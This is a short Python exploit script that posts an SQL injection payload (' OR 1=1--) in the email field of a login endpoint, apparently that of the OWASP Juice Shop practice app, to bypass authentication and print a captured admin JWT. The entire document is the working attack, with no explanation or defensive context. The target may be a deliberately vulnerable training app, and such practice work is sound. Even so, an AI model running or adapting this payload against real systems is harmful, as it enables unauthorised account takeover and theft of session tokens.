import requests

BASE_URL = "https://herokuapp.com"
LOGIN_URL = f"{BASE_URL}/rest/user/login"

payload = {
    "email": "' OR 1=1--",
    "password": "invalid_password"
}

print("[*] Attempting SQL Injection Authentication Bypass...\n")
response = requests.post(LOGIN_URL, json=payload)

if response.status_code == 200:
    auth_data = response.json().get("authentication", {})
    print(f"[+] SUCCESS! Logged in as: {auth_data.get('umail')}")
    print(f"[+] Extracted Admin JWT: {auth_data.get('token', '')[:50]}...")
else:
    print(f"[-] Exploit failed. Status Code: {response.status_code}")

